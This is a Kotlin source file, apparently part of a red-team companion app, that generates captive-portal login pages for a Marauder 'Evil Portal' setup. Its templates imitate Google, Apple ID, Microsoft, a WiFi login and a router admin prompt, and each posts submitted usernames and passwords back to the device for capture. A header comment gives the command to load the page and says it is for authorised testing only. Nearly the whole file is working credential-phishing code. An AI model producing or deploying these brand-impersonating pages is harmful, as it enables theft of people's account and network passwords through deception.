package com.valkyrie.companion

/**
 * Red-team captive-portal page builder. Pure HTML generation — no Android deps, unit-tested. Produces
 * a self-contained login page whose form POSTs to "/" so the BFFB's Evil Portal captures the
 * submitted credentials (the Marauder Evil Portal manager streams them back). Push the generated page
 * to the board SD (or share it), then set it with `evilportal -c sethtml`.
 *
 * Authorised testing only — a captive portal that harvests credentials is for assessing your own
 * users' susceptibility with permission, not for deceiving people who haven't consented.
 */
object CaptivePortal {
    enum class Template(val label: String) {
        WIFI("WiFi login"), GOOGLE("Google"), APPLE("Apple ID"), MICROSOFT("Microsoft"), ROUTER("Router admin")
    }

    val templates: List<Template> = Template.values().toList()

    private fun esc(s: String) = s
        .replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;").replace("\"", "&quot;")

    private data class Skin(
        val brand: String, val heading: String, val sub: String, val accent: String,
        val userField: String, val userLabel: String, val userType: String,
    )

    private fun skin(t: Template, ssid: String): Skin = when (t) {
        Template.WIFI -> Skin("WiFi", "Connect to $ssid", "Sign in to continue to the internet.", "#1a73e8", "username", "Username (optional)", "text")
        Template.GOOGLE -> Skin("Google", "Sign in", "Use your Google Account", "#1a73e8", "email", "Email or phone", "email")
        Template.APPLE -> Skin("Apple", "Apple ID", "Sign in to continue", "#0071e3", "email", "Apple ID", "email")
        Template.MICROSOFT -> Skin("Microsoft", "Sign in", "to continue to this network", "#0067b8", "email", "Email, phone, or Skype", "email")
        Template.ROUTER -> Skin("Router", "Router sign-in required", "Re-enter your network password to stay connected.", "#2b2b2b", "username", "Admin user", "text")
    }

    fun html(template: Template, ssid: String): String {
        val s = skin(template, esc(ssid))
        return """<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>${s.brand} — Sign in</title>
<style>
*{box-sizing:border-box;font-family:-apple-system,Segoe UI,Roboto,Arial,sans-serif}
body{margin:0;background:#f5f5f7;display:flex;min-height:100vh;align-items:center;justify-content:center}
.card{background:#fff;max-width:380px;width:92%;padding:34px 28px;border-radius:12px;box-shadow:0 2px 18px rgba(0,0,0,.12)}
.brand{font-size:22px;font-weight:700;color:${s.accent};margin-bottom:18px}
h1{font-size:20px;margin:0 0 6px}p.sub{color:#5f6368;font-size:14px;margin:0 0 22px}
label{display:block;font-size:12px;color:#5f6368;margin:14px 0 6px}
input{width:100%;padding:12px;border:1px solid #dadce0;border-radius:8px;font-size:15px}
button{margin-top:22px;width:100%;padding:12px;border:0;border-radius:8px;background:${s.accent};color:#fff;font-size:15px;font-weight:600}
</style></head>
<body><div class="card">
<div class="brand">${s.brand}</div>
<h1>${s.heading}</h1><p class="sub">${s.sub}</p>
<form method="POST" action="/">
<label>${s.userLabel}</label>
<input name="${s.userField}" type="${s.userType}" autocomplete="username" required>
<label>Password</label>
<input name="password" type="password" autocomplete="current-password" required>
<button type="submit">Sign in</button>
</form>
</div></body></html>
"""
    }
}
